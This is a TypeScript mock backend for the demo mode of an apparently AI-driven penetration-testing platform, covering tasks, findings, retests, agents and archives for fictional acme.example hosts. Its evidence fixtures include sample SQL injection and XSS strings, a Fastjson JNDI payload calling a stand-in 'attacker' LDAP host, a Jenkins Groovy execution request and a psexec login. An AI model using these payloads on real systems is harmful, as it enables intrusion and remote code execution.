// SPDX-License-Identifier: AGPL-3.0-or-later
// In-memory backend for NEXT_PUBLIC_MOCK=1. Unmatched routes still answer with a
// safe default so no page can crash on an endpoint the demo does not model.

import {
  classifyCompanyScopeLine,
  companyScopeRuleError,
  isCompanyScopeKind,
  normalizeCompanyScopeValue,
} from "../company-scope";
import type {
  Activity,
  ArchiveBatchItem,
  Asset,
  BatchControlItem,
  Company,
  CompanyScopeRule,
  Conversation,
  EvidenceBodyPreview,
  FindingAsset,
  FindingRetest,
  FindingTraffic,
  FindingTrafficBinding,
  IntentAsset,
  RuntimeAgent,
  RuntimeAgentRosterEntry,
  RuntimeLimits,
  RuntimeMessage,
  ScopeRow,
  Task,
  TaskArchive,
  TaskAssetMutation,
  TaskAssetScopeMutation,
  TaskCategory,
  TaskLLMResolution,
  TaskScopeRow,
  TaskTemplate,
  TrafficEvidenceRole,
  TrafficEvidenceSnapshot,
  UnifiedSessionItem,
} from "../types";
import * as D from "./data";

function delay(ms = 120): Promise<void> {
  const { promise, resolve } = Promise.withResolvers<void>();
  setTimeout(resolve, ms);
  return promise;
}

// Routes mutate these copies; exported fixtures stay pristine for HMR and tests.
const mockInterceptHistory = structuredClone(D.interceptHistory);
const mockInterceptPending = structuredClone(D.interceptPending);
const mockInterceptDetails = structuredClone(D.interceptDetails);
const mockTasks = structuredClone(D.tasks);
const mockFindings = structuredClone(D.findings);
const mockLLMRecords = structuredClone(D.llmRecords);
const mockTaskTemplates = structuredClone(D.taskTemplates);
const mockTaskCategories = structuredClone(D.taskCategories);
const mockConversations = structuredClone(D.conversations);
const mockRetests: FindingRetest[] = [
  {
    id: 1,
    finding_id: 12,
    conversation_id: 101,
    status: "completed",
    verdict: "reproduced",
    notes: "Independent retester verified unauthenticated /api/import deserialization on fresh session.",
    summary:
      "Reproduced unauthenticated Fastjson @type deserialization on shop.acme.example/api/import with fresh SHA-256 bound traffic snapshot.",
    evidence: "POST /api/import triggered out-of-band callback and confirmed command execution under www-data.",
    error: "",
    created_at: D.T("2026-07-26T02:10:00Z"),
    started_at: D.T("2026-07-26T02:10:04Z"),
    finished_at: D.T("2026-07-26T02:11:32Z"),
  },
  {
    id: 2,
    finding_id: 1,
    conversation_id: 102,
    status: "completed",
    verdict: "reproduced",
    notes: "Verify error-based SQLi on www.acme.example/search without prior cookies.",
    summary: "Confirmed MSSQL conversion error echo on unauthenticated GET /search?q= payload; fresh traffic attached.",
    evidence: "Response echoed Microsoft SQL Server version string via CONVERT(int,@@version).",
    error: "",
    created_at: D.T("2026-07-26T02:25:00Z"),
    started_at: D.T("2026-07-26T02:25:03Z"),
    finished_at: D.T("2026-07-26T02:26:11Z"),
  },
  {
    id: 3,
    finding_id: 4,
    conversation_id: 103,
    status: "completed",
    verdict: "fixed",
    notes: "Retest reflected XSS after output encoding patch.",
    summary: "Output encoding now escapes < and > in search result title; script payload no longer executes.",
    evidence: "GET /search?q=<script>alert(1)</script> rendered &lt;script&gt; verbatim in HTML body.",
    error: "",
    created_at: D.T("2026-07-26T03:05:00Z"),
    started_at: D.T("2026-07-26T03:05:02Z"),
    finished_at: D.T("2026-07-26T03:05:44Z"),
  },
];
const mockRetestMessages: Record<number, Activity[]> = {};
let mockEmergencyStop: { active: boolean; reason: string; updated_by: string; updated_at: string } = {
  active: false,
  reason: "",
  updated_by: "",
  updated_at: "",
};

const mockExchangeById = new Map((D.traffic.exchanges ?? []).map((exchange) => [exchange.id, exchange]));

interface MockBindingSeed {
  traffic_id: string;
  role: TrafficEvidenceRole;
  note?: string;
}

const mockFindingTrafficSeeds: Record<string, MockBindingSeed[]> = {
  "f-1": [
    { traffic_id: "x-2", role: "proof", note: "q parameter injection payload; the response echoes the MSSQL error." },
  ],
  "f-2": [
    { traffic_id: "x-8", role: "baseline", note: "Own order id=1001, as a normal baseline." },
    { traffic_id: "x-9", role: "proof", note: "Changing id=1002 reads another user's order without authorization." },
  ],
  "f-12": [
    { traffic_id: "x-15", role: "proof", note: "Fastjson @type JNDI payload that triggers a callback." },
    { traffic_id: "x-16", role: "verification", note: "A second request confirms command execution landed." },
  ],
  "f-15": [
    { traffic_id: "x-17", role: "baseline", note: "The Jenkins Script Console is reachable without authorization." },
    { traffic_id: "x-18", role: "proof", note: "scriptText executes a Groovy command and returns SYSTEM." },
  ],
  "f-17": [{ traffic_id: "x-19", role: "proof", note: "psexec logs into the domain controller DC01 as svc_deploy." }],
};

const mockEvidenceBodies: Record<string, { req: string; resp: string }> = {
  "x-2": {
    req: "q=1' AND 1=CONVERT(int,@@version)--",
    resp: '{"error":"Conversion failed when converting the nvarchar value \'Microsoft SQL Server 2019 ...\' to data type int."}',
  },
  "x-8": { req: "", resp: '{"order_id":1001,"user_id":42,"amount":199.00}' },
  "x-9": {
    req: "",
    resp: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"100 Example Way, Suite 400","phone":"+1-555-0199"}',
  },
  "x-15": {
    req: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}',
    resp: '{"status":"error","message":"internal server error"}',
  },
  "x-16": { req: '{"cmd":"id"}', resp: '{"status":"ok","out":"uid=33(www-data) gid=33(www-data)"}' },
  "x-17": { req: "", resp: "<html><title>Jenkins Script Console</title>..." },
  "x-18": { req: "script=println 'whoami'.execute().text", resp: "nt authority\\system" },
  "x-19": { req: "[psexec] acme/svc_deploy@10.10.10.10", resp: "[*] Got SYSTEM on DC01" },
};

const mockFindingTraffic: Record<string, FindingTrafficBinding[]> = {};
const mockFindingTrafficVersion: Record<string, number> = {};
let mockBindingSeq = 900;

function mockBuildSnapshot(trafficId: string): TrafficEvidenceSnapshot {
  const exchange = mockExchangeById.get(trafficId);
  const capturedAt = exchange ? Math.floor(Date.parse(exchange.ts) / 1000) : 0;
  let pathAndQuery = "/";
  try {
    if (exchange) pathAndQuery = new URL(exchange.url).pathname + new URL(exchange.url).search;
  } catch {
    // Keep the root path.
  }
  const body = mockEvidenceBodies[trafficId];
  return {
    id: `snap-${trafficId}`,
    source_traffic_id: trafficId,
    captured_at: capturedAt,
    url: exchange?.url ?? "",
    method: exchange?.method ?? "GET",
    status: exchange?.status ?? 0,
    content_type: exchange?.content_type ?? "",
    req_head: `${exchange?.method ?? "GET"} ${pathAndQuery} HTTP/1.1\nHost: ${exchange?.host ?? ""}`,
    resp_head: `HTTP/1.1 ${exchange?.status ?? 0}\nContent-Type: ${exchange?.content_type ?? ""}`,
    req_hash: `req-${trafficId}`,
    resp_hash: `resp-${trafficId}`,
    req_len: body ? new TextEncoder().encode(body.req).length : 0,
    resp_len: exchange?.resp_len ?? (body ? new TextEncoder().encode(body.resp).length : 0),
  };
}

function mockTrafficBindings(findingId: string): FindingTrafficBinding[] {
  if (!mockFindingTraffic[findingId]) {
    const seeds = mockFindingTrafficSeeds[findingId] ?? [];
    mockFindingTraffic[findingId] = seeds.map((seed, index) => ({
      id: String(++mockBindingSeq),
      finding_id: findingId,
      snapshot_id: `snap-${seed.traffic_id}`,
      role: seed.role,
      note: seed.note ?? "",
      position: index,
      created_at: new Date(Date.now() - (seeds.length - index) * 1000).toISOString(),
      snapshot: mockBuildSnapshot(seed.traffic_id),
    }));
    mockFindingTrafficVersion[findingId] = 1;
  }
  return mockFindingTraffic[findingId];
}

function mockTrafficSummary(findingId: string): FindingTraffic {
  const bindings = mockTrafficBindings(findingId).map((binding, index) => ({
    ...binding,
    position: index,
    snapshot: { ...binding.snapshot, req_head: "", resp_head: "" },
  }));
  const version = mockFindingTrafficVersion[findingId] ?? 1;
  return { finding_id: findingId, version, report_version: version, bindings };
}

const mockTrafficCount = (findingId: string) => mockTrafficBindings(findingId).length;

function mockEvidencePreview(text: string): EvidenceBodyPreview {
  return { content: text, offset: 0, total: text.length, next_offset: text.length, truncated: false, binary: false };
}

function advanceMockRetests() {
  for (const retest of mockRetests) {
    if (retest.status !== "running" || retest.conversation_id == null) continue;
    if (Date.now() - Date.parse(retest.created_at) < 15000) continue;
    retest.status = "completed";
    retest.verdict = "inconclusive";
    retest.summary =
      "The demo environment did not run real verification, so the finding's current status cannot be confirmed.";
    retest.evidence =
      "### Demo record\n\nLinked to the original finding. This environment has no real Agent connected and sent no requests to the target; run the retest in a real deployment.";
    retest.finished_at = new Date().toISOString();
    mockRetestMessages[retest.conversation_id].push({
      seq: 3,
      worker: "retester",
      ts: retest.finished_at,
      kind: "text",
      summary: retest.summary,
      detail: retest.evidence,
    });
  }
}

function stopMockRetest(conversationId: number) {
  for (const retest of mockRetests) {
    if (retest.conversation_id !== conversationId || !["pending", "running"].includes(retest.status)) continue;
    retest.status = "stopped";
    retest.finished_at = new Date().toISOString();
    retest.error = "Demo retest stopped";
  }
}

const mockIntents = structuredClone(D.intents);
const mockCompanies = structuredClone(D.companies);
const mockAssets = structuredClone(D.assets);
const mockActivity = structuredClone(D.activity);

const mockRuntimeLimits: RuntimeLimits = {
  max_concurrent_workers: 4,
  max_depth: 2,
  max_lifetime_instances: 32,
  max_turns: 12,
  max_generations: 4,
  max_message_bytes: 8192,
  max_context_bytes: 16384,
  max_admitted_messages: 200,
  max_reply_hops: 8,
};
const mockSpawnTools = ["bash", "read_file", "write_file", "http_request", "browser"];
let nextMockRuntimeID = 910;

const mockRuntimeAgents: RuntimeAgent[] = [
  {
    id: 900,
    exploration_id: 1,
    name: "Coordinator",
    agent_key: "planner",
    state: "running",
    generation: 1,
    depth: 0,
    brief: "Root planner for the engagement.",
    context: "",
    context_node_ids: [],
    tool_names: [],
    max_turns: 12,
    result: "",
    created_at: "2026-07-24T08:00:00Z",
    updated_at: "2026-07-24T09:30:00Z",
  },
  {
    id: 901,
    exploration_id: 1,
    parent_id: 900,
    intent_id: "i3" as unknown as number,
    name: "Injection prober",
    agent_key: "worker",
    state: "running",
    generation: 2,
    depth: 1,
    brief: "Probe the search API for injection and report reproducible evidence.",
    context: "Stay on the www host; use the existing test account.",
    context_node_ids: [3],
    tool_names: ["bash", "http_request"],
    max_turns: 8,
    result: "",
    created_at: "2026-07-24T08:20:00Z",
    updated_at: "2026-07-24T09:29:00Z",
  },
  {
    id: 902,
    exploration_id: 1,
    parent_id: 901,
    intent_id: "i5" as unknown as number,
    name: "API auth mapper",
    agent_key: "worker",
    state: "paused",
    generation: 1,
    depth: 2,
    brief: "Map object authorization boundaries on api.acme.example.",
    context: "",
    context_node_ids: [],
    tool_names: ["http_request"],
    max_turns: 12,
    result: "",
    created_at: "2026-07-24T08:35:00Z",
    updated_at: "2026-07-24T09:15:00Z",
  },
];
const mockRuntimeMessages: RuntimeMessage[] = [
  {
    id: 1,
    exploration_id: 1,
    sender_id: 0,
    recipient_id: 901,
    sender_generation: 0,
    delivery_generation: 2,
    client_id: "seed-1",
    body: "Focus on the q parameter first; record the raw request and response.",
    kind: "message",
    state: "acknowledged",
    sender_name: "Operator",
    recipient_name: "Injection prober",
    created_at: D.T("2026-07-26T03:38:00Z"),
    delivered_at: D.T("2026-07-26T03:38:02Z"),
    acknowledged_at: D.T("2026-07-26T03:39:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    sender_id: 901,
    recipient_id: 900,
    reply_to_id: 1,
    sender_generation: 2,
    delivery_generation: 1,
    client_id: "seed-2",
    body: "Parameter q is injectable on www.acme.example/search; attached raw MSSQL error proof snapshot.",
    kind: "message",
    state: "acknowledged",
    sender_name: "Injection prober",
    recipient_name: "Coordinator",
    created_at: D.T("2026-07-26T03:44:00Z"),
    delivered_at: D.T("2026-07-26T03:44:01Z"),
    acknowledged_at: D.T("2026-07-26T03:44:20Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    sender_id: 902,
    recipient_id: 900,
    sender_generation: 1,
    delivery_generation: 1,
    client_id: "seed-3",
    body: "Confirmed Critical Fastjson RCE on shop.acme.example/api/import (CVSS 10.0, CWE-502). Handing off to retester.",
    kind: "result",
    state: "delivered",
    sender_name: "API auth mapper",
    recipient_name: "Coordinator",
    created_at: D.T("2026-07-26T03:52:00Z"),
    delivered_at: D.T("2026-07-26T03:52:01Z"),
  },
];
const mockSpawnReplays = new Map<string, { signature: string; agentID: number }>();
const mockMessageReplays = new Map<string, { signature: string; messageID: number }>();

function runtimeMessageSummary(agentID: number) {
  const summary = { queued: 0, delivered: 0, acknowledged: 0 };
  for (const message of mockRuntimeMessages) {
    if (message.sender_id !== agentID && message.recipient_id !== agentID) continue;
    summary[message.state] += 1;
  }
  return summary;
}

function runtimeRoster(): {
  agents: RuntimeAgentRosterEntry[];
  limits: RuntimeLimits;
  spawn_tools: string[];
} {
  return {
    agents: mockRuntimeAgents.map((agent) => {
      const relevant = mockRuntimeMessages.filter(
        (message) => message.sender_id === agent.id || message.recipient_id === agent.id,
      );
      return {
        ...agent,
        message_summary: runtimeMessageSummary(agent.id),
        last_message_at: relevant.length ? relevant[relevant.length - 1].created_at : null,
      };
    }),
    limits: mockRuntimeLimits,
    spawn_tools: mockSpawnTools,
  };
}

function spawnMockRuntimeAgent(
  _taskID: string,
  body: Record<string, unknown>,
): { agent: RuntimeAgent; created: boolean } {
  const clientID = String(body.client_id ?? "").trim();
  if (!clientID) throw new Error("client_id is required");
  const signature = JSON.stringify({ ...body, client_id: undefined });
  const replay = mockSpawnReplays.get(clientID);
  if (replay) {
    if (replay.signature !== signature) throw new Error("client_id conflict: spawn fields changed");
    const agent = mockRuntimeAgents.find((item) => item.id === replay.agentID);
    if (!agent) throw new Error("spawned agent not found");
    return { agent, created: false };
  }
  const name = String(body.name ?? "").trim();
  const brief = String(body.brief ?? "").trim();
  if (!name || !brief) throw new Error("name and brief are required");
  if (mockRuntimeAgents.some((agent) => agent.name.toLowerCase() === name.toLowerCase())) {
    throw new Error(`agent name "${name}" is already used in this engagement`);
  }
  const context = String(body.context ?? "").trim();
  if (new TextEncoder().encode(context).length > mockRuntimeLimits.max_context_bytes) {
    throw new Error("context exceeds the byte limit");
  }
  const parentID = Number(body.parent_id ?? 900);
  const parent = mockRuntimeAgents.find((agent) => agent.id === parentID);
  if (!parent) throw new Error("parent agent not found");
  if (parent.depth >= mockRuntimeLimits.max_depth) throw new Error("depth limit reached");
  const workers = mockRuntimeAgents.filter((agent) => agent.agent_key !== "planner").length;
  if (workers >= mockRuntimeLimits.max_lifetime_instances) throw new Error("lifetime worker limit reached");
  const id = nextMockRuntimeID++;
  const intentID = `i${id}`;
  mockIntents.unshift({
    id: intentID,
    type: "intent",
    payload: JSON.stringify({ summary: name }),
    priority: 0,
    state: "running",
    origin: "user",
    ts: new Date().toISOString(),
  });
  const agent: RuntimeAgent = {
    id,
    exploration_id: 1,
    parent_id: parentID,
    intent_id: intentID as unknown as number,
    name,
    agent_key: "worker",
    state: "running",
    generation: 1,
    depth: parent.depth + 1,
    brief,
    context,
    context_node_ids: Array.isArray(body.context_node_ids)
      ? body.context_node_ids.map(Number).filter(Number.isFinite)
      : [],
    tool_names: Array.isArray(body.tool_names)
      ? body.tool_names.map(String).filter((key) => mockSpawnTools.includes(key))
      : [],
    max_turns: Math.min(mockRuntimeLimits.max_turns, Math.max(1, Number(body.max_turns) || 12)),
    result: "",
    created_at: new Date().toISOString(),
    updated_at: new Date().toISOString(),
  };
  mockRuntimeAgents.push(agent);
  mockSpawnReplays.set(clientID, { signature, agentID: id });
  return { agent, created: true };
}

function mockAgentMessages(agentID: number, after: number, limit: number) {
  const matches = mockRuntimeMessages.filter(
    (message) => (message.sender_id === agentID || message.recipient_id === agentID) && message.id > after,
  );
  const page = matches.slice(0, limit);
  return { messages: page, next_after: page.length ? page[page.length - 1].id : after };
}

function mockTaskRuntimeMessages(after: number, limit: number) {
  const matches = mockRuntimeMessages.filter((message) => message.id > after);
  const page = matches.slice(0, limit);
  return { messages: page, next_after: page.length ? page[page.length - 1].id : after };
}

function mockUnifiedSessions(): { sessions: UnifiedSessionItem[] } {
  const activeWorkers = mockRuntimeAgents.filter(
    (agent) => agent.agent_key === "worker" && (agent.state === "running" || agent.state === "queued"),
  ).length;
  const sessions: UnifiedSessionItem[] = [];

  for (const task of mockTasks) {
    const view = publicMockTask(task);
    const findings = view.findings;
    const findingsCount =
      (findings?.critical ?? 0) + (findings?.high ?? 0) + (findings?.medium ?? 0) + (findings?.low ?? 0);
    const pendingApprovals = mockInterceptPending.filter(
      (item) => item.status === "pending" && item.task_id === task.id,
    ).length;
    const title = view.name?.trim() || view.description?.trim() || view.goal?.trim() || `Task #${task.id}`;
    const hasScope = (mockTaskScopes.get(task.id) ?? []).length > 0;
    sessions.push({
      key: `task:${task.id}`,
      kind: "task",
      id: task.id,
      title,
      status: view.status,
      pinned: Boolean(view.pinned),
      archived: false,
      running: view.status === "running",
      active_agents: view.status === "running" ? Math.max(activeWorkers, view.in_flight ?? 0) : 0,
      pending_approvals: pendingApprovals,
      pending_questions: 0,
      findings_count: findingsCount,
      authorized_scope_configured: hasScope,
      updated_at: view.last_activity?.trim()
        ? view.last_activity
        : view.last_activity_unix
          ? new Date(view.last_activity_unix * 1000).toISOString()
          : view.created_at,
      created_at: view.created_at,
    });
  }

  for (const conversation of mockConversations) {
    const id = String(conversation.id);
    const running = Boolean(conversation.running);
    const pendingApprovals = mockInterceptPending.filter(
      (item) => item.status === "pending" && item.conversation_id === conversation.id,
    ).length;
    sessions.push({
      key: `conversation:${id}`,
      kind: "conversation",
      id,
      title: conversation.title?.trim() || `Conversation #${id}`,
      status: running ? "running" : "idle",
      agent_key: conversation.agent_key,
      pinned: Boolean(conversation.pinned),
      archived: false,
      running,
      active_agents: running ? 1 : 0,
      pending_approvals: pendingApprovals,
      pending_questions: 0,
      findings_count: 0,
      updated_at: conversation.updated_at || conversation.created_at,
      created_at: conversation.created_at,
    });
  }

  sessions.sort((a, b) => {
    if (a.pinned !== b.pinned) return a.pinned ? -1 : 1;
    if (a.updated_at !== b.updated_at) return a.updated_at > b.updated_at ? -1 : 1;
    return a.key.localeCompare(b.key);
  });

  return { sessions };
}

function sendMockRuntimeMessage(
  agentID: number,
  body: Record<string, unknown>,
): { message: RuntimeMessage; created: boolean } {
  const agent = mockRuntimeAgents.find((item) => item.id === agentID);
  if (!agent) throw new Error("agent not found");
  const clientID = String(body.client_id ?? "").trim();
  const text = String(body.body ?? "").trim();
  if (!clientID) throw new Error("client_id is required");
  const signature = JSON.stringify({ agentID, body: text, reply_to_id: body.reply_to_id ?? 0, resume: body.resume });
  const replay = mockMessageReplays.get(clientID);
  if (replay) {
    if (replay.signature !== signature) throw new Error("client_id conflict: message content changed");
    const message = mockRuntimeMessages.find((item) => item.id === replay.messageID);
    if (!message) throw new Error("message not found");
    return { message, created: false };
  }
  if (!text) throw new Error("body is required");
  if (new TextEncoder().encode(text).length > mockRuntimeLimits.max_message_bytes) {
    throw new Error("message exceeds the byte limit");
  }
  const resume = body.resume === true;
  if (agent.state === "paused" && !resume) throw new Error("agent is paused; retry with resume=true");
  if (agent.state !== "running" && agent.state !== "idle" && agent.state !== "paused") {
    throw new Error("agent is not accepting messages");
  }
  const replyTo = Number(body.reply_to_id ?? 0);
  if (replyTo && !mockRuntimeMessages.some((message) => message.id === replyTo)) {
    throw new Error("reply target not found");
  }
  if (agent.state === "paused") {
    agent.state = "running";
    const intent = mockIntents.find((item) => String(item.id) === String(agent.intent_id));
    if (intent) intent.state = "running";
    agent.updated_at = new Date().toISOString();
  }
  const id = mockRuntimeMessages.reduce((maximum, message) => Math.max(maximum, message.id), 0) + 1;
  const message: RuntimeMessage = {
    id,
    exploration_id: 1,
    sender_id: 0,
    recipient_id: agentID,
    ...(replyTo ? { reply_to_id: replyTo } : {}),
    sender_generation: 0,
    delivery_generation: 0,
    client_id: clientID,
    body: text,
    kind: "message",
    state: "queued",
    sender_name: "Operator",
    recipient_name: agent.name,
    created_at: new Date().toISOString(),
  };
  mockRuntimeMessages.push(message);
  mockMessageReplays.set(clientID, { signature, messageID: id });
  return { message, created: true };
}

type MockTaskArchiveSnapshot = {
  task: Task;
  numericTaskID: number;
  assetIDs: number[];
  assetSources: Array<[number, MockTaskAssetSource]>;
};
type MockTaskArchive = TaskArchive & { snapshot: MockTaskArchiveSnapshot };
const mockTaskArchives: MockTaskArchive[] = [];
let nextMockTaskArchiveId = 1;
const mockTaskAssetIds = new Map(D.tasks.map((task, index) => [task.id, index + 1]));
const mockTaskScopes = new Map<string, TaskScopeRow[]>([
  [
    "t-acme-web",
    [
      { id: 101, task_id: 1, kind: "root_domain", domain: "acme.example", source: "manual" },
      { id: 102, task_id: 1, kind: "cidr", net: "10.10.10.0/24", source: "manual" },
    ],
  ],
  ["t-acme-api", [{ id: 103, task_id: 2, kind: "subdomain", domain: "api.acme.example", source: "manual" }]],
  ["t-shop-pay", [{ id: 104, task_id: 3, kind: "subdomain", domain: "shop.acme.example", source: "manual" }]],
  ["t-vpn-edge", [{ id: 105, task_id: 4, kind: "root_domain", domain: "acme.example", source: "manual" }]],
]);
type MockTaskAssetSource = Pick<Asset, "task_source" | "task_source_summary" | "task_source_node_id">;
const mockTaskAssetSources = new Map<string, MockTaskAssetSource>();
let nextMockTaskAssetId = D.tasks.length + 1;
let mockActiveTask = D.ACTIVE_TASK;

const taskAssetSourceKey = (taskId: string, assetId: number) => JSON.stringify([taskId, assetId]);

function publicMockTaskArchive(archive: MockTaskArchive): TaskArchive {
  const { snapshot: _snapshot, ...item } = archive;
  return structuredClone(item);
}

function mockArchiveTaskId(taskId: string): number {
  const numeric = Number(taskId);
  if (Number.isSafeInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetId(taskId) ?? 0;
}

function mockTaskArchiveBlocker(taskId: string): string | undefined {
  return mockTasks.find(
    (candidate) =>
      candidate.id !== taskId &&
      (candidate.source_task_ids ?? []).map(String).includes(taskId) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  )?.id;
}

function publicMockTask(task: Task): Task {
  const item = structuredClone(task);
  const blocker = mockTaskArchiveBlocker(task.id);
  if (blocker) item.archive_blocked_by_task_id = blocker;
  else delete item.archive_blocked_by_task_id;
  return item;
}

function mockArchiveTask(taskId: string): MockTaskArchive {
  const task = mockTasks.find((item) => item.id === taskId);
  if (!task) throw new Error("task not found");
  if (!["paused", "done", "failed", "timeout"].includes(task.status) && !task.paused) {
    throw new Error(task.queued ? "A queued task must be paused first" : "A running task must be paused first");
  }
  const existing = mockTaskArchives.find((item) => item.task_id === mockArchiveTaskId(taskId));
  if (existing) throw new Error("task is already in the archive queue");
  const dependent = mockTasks.find(
    (candidate) =>
      candidate.id !== taskId &&
      (candidate.source_task_ids ?? []).map(String).includes(taskId) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  );
  if (dependent)
    throw new Error(`The task is directly inherited by unarchived task #${dependent.id} and cannot be archived yet`);

  const numericTaskId = mockArchiveTaskId(taskId);
  const assetIds = mockAssets.filter((asset) => asset.task_ids.includes(numericTaskId)).map((asset) => asset.id);
  const assetSources: Array<[number, MockTaskAssetSource]> = [];
  for (const assetId of assetIds) {
    const source = mockTaskAssetSources.get(taskAssetSourceKey(taskId, assetId));
    if (source) assetSources.push([assetId, structuredClone(source)]);
  }
  const taskFindings = mockFindings.filter((finding) => finding.task_id === taskId);
  const taskRecords = mockLLMRecords.filter((record) => record.task_id === taskId);
  const tokens = task.tokens ?? { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 };
  const now = new Date().toISOString();
  const archive: MockTaskArchive = {
    id: nextMockTaskArchiveId++,
    task_id: numericTaskId,
    state: "archive_queued",
    phase: "Waiting to archive",
    progress: 0,
    format_version: 1,
    original_size: 0,
    compressed_size: 0,
    task_name: task.name ?? "",
    task_description: task.description,
    task_goal: task.goal,
    original_status: task.status,
    category_id: task.category_id,
    category_name: task.category_name,
    source_task_ids: (task.source_task_ids ?? []).map(mockArchiveTaskId).filter((id) => id > 0),
    remaining_timeout_seconds: 0,
    data_counts: { assets: assetIds.length, findings: taskFindings.length, llm_records: taskRecords.length },
    aggregate_stats: {
      tokens: {
        calls: taskRecords.length,
        input_tokens: tokens.input_tokens,
        output_tokens: tokens.output_tokens,
        cache_read_tokens: tokens.cache_read_tokens,
        cache_write_tokens: tokens.cache_write_tokens,
      },
      findings: taskFindings.reduce<Record<string, number>>((counts, finding) => {
        counts[finding.severity] = (counts[finding.severity] ?? 0) + 1;
        return counts;
      }, {}),
    },
    requested_at: now,
    created_at: now,
    updated_at: now,
    snapshot: { task: structuredClone(task), numericTaskID: numericTaskId, assetIDs: assetIds, assetSources },
  };
  mockTaskArchives.unshift(archive);
  setTimeout(() => {
    if (archive.state !== "archive_queued") return;
    archive.state = "archiving";
    archive.phase = "Compressing task data";
    archive.progress = 55;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "archiving" && archive.state !== "archive_queued") return;
    archive.state = "ready";
    archive.phase = "Archive complete";
    archive.progress = 100;
    archive.archived_at = new Date().toISOString();
    archive.updated_at = archive.archived_at;
    archive.original_size = Math.max(4096, JSON.stringify(archive.snapshot).length * 4);
    archive.compressed_size = Math.max(1024, Math.round(archive.original_size * 0.32));
    const index = mockTasks.findIndex((item) => item.id === taskId);
    if (index >= 0) mockTasks.splice(index, 1);
    for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((id) => id !== numericTaskId);
    deleteMockTaskAssetSources(taskId);
    if (mockActiveTask === taskId) {
      mockActiveTask = mockTasks[0]?.id ?? "";
      for (const item of mockTasks) item.active = item.id === mockActiveTask;
    }
  }, 500);
  return archive;
}

function mockRestoreArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "restore_failed") {
    throw new Error("the archive's current state cannot be restored");
  }
  archive.state = "restore_queued";
  archive.phase = "Waiting to restore";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "restore_queued") return;
    archive.state = "restoring";
    archive.phase = "Restoring task data";
    archive.progress = 60;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "restoring" && archive.state !== "restore_queued") return;
    const restored = structuredClone(archive.snapshot.task);
    restored.active = false;
    restored.queued = false;
    if (!mockTasks.some((task) => task.id === restored.id)) mockTasks.push(restored);
    mockTaskAssetIds.set(restored.id, archive.snapshot.numericTaskID);
    for (const assetId of archive.snapshot.assetIDs) {
      const asset = mockAssets.find((candidate) => candidate.id === assetId);
      if (asset && !asset.task_ids.includes(archive.snapshot.numericTaskID))
        asset.task_ids.push(archive.snapshot.numericTaskID);
    }
    for (const [assetId, source] of archive.snapshot.assetSources) {
      setMockTaskAssetSource(restored.id, assetId, source);
    }
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
    sortMockTasks();
  }, 500);
}

function mockDeleteArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "delete_failed") {
    throw new Error("the archive's current state does not allow permanent deletion");
  }
  const dependent = mockTaskArchives.find(
    (candidate) => candidate.id !== archive.id && candidate.source_task_ids.includes(archive.task_id),
  );
  if (dependent) {
    throw new Error(`The archive is still depended on by task #${dependent.task_id} and cannot be permanently deleted`);
  }
  archive.state = "delete_queued";
  archive.phase = "Waiting for permanent deletion";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "delete_queued") return;
    archive.state = "deleting";
    archive.phase = "Deleting archive package";
    archive.progress = 70;
  }, 100);
  setTimeout(() => {
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
  }, 450);
}

function setMockTaskAssetSource(taskId: string, assetId: number, source: MockTaskAssetSource) {
  mockTaskAssetSources.set(taskAssetSourceKey(taskId, assetId), source);
}

function mockAssetForTask(taskId: string, asset: Asset): Asset {
  const source = mockTaskAssetSources.get(taskAssetSourceKey(taskId, asset.id));
  return source ? { ...asset, ...source } : asset;
}

function deleteMockTaskAssetSources(taskId: string, assetId?: number) {
  if (assetId !== undefined) {
    mockTaskAssetSources.delete(taskAssetSourceKey(taskId, assetId));
    return;
  }
  for (const key of mockTaskAssetSources.keys()) {
    const [linkedTaskId] = JSON.parse(key) as [string, number];
    if (linkedTaskId === taskId) mockTaskAssetSources.delete(key);
  }
}

function mockTaskAssetId(taskId: string): number | undefined {
  const numeric = Number(taskId);
  if (Number.isInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetIds.get(taskId);
}

function mockAssetCounts(taskId?: string | null): Record<string, number> {
  const numericTaskId = taskId ? mockTaskAssetId(taskId) : undefined;
  return mockAssets.reduce<Record<string, number>>((counts, asset) => {
    if (taskId && (numericTaskId === undefined || !asset.task_ids.includes(numericTaskId))) return counts;
    counts[asset.type] = (counts[asset.type] ?? 0) + 1;
    return counts;
  }, {});
}

function mockAssetMatchesDsl(asset: Asset, dsl: string): boolean {
  const query = dsl
    .replaceAll(/[()"]/g, " ")
    .replaceAll(/\b(?:AND|OR)\b/gi, " ")
    .replaceAll(/\b[a-z_][a-z0-9_]*(?:==|!=|>=|<=|=|>|<)/gi, " ")
    .trim()
    .toLowerCase();
  if (!query) return true;
  const haystack = JSON.stringify(asset).toLowerCase();
  return query.split(/\s+/).every((term) => haystack.includes(term));
}

function mockFindingMatchesQuery(finding: (typeof mockFindings)[number], query: string | null): boolean {
  const needle = query?.trim().toLowerCase();
  if (!needle) return true;
  return [finding.name, finding.vulnclass, finding.summary, finding.evidence, finding.report].some((value) =>
    String(value ?? "")
      .toLowerCase()
      .includes(needle),
  );
}

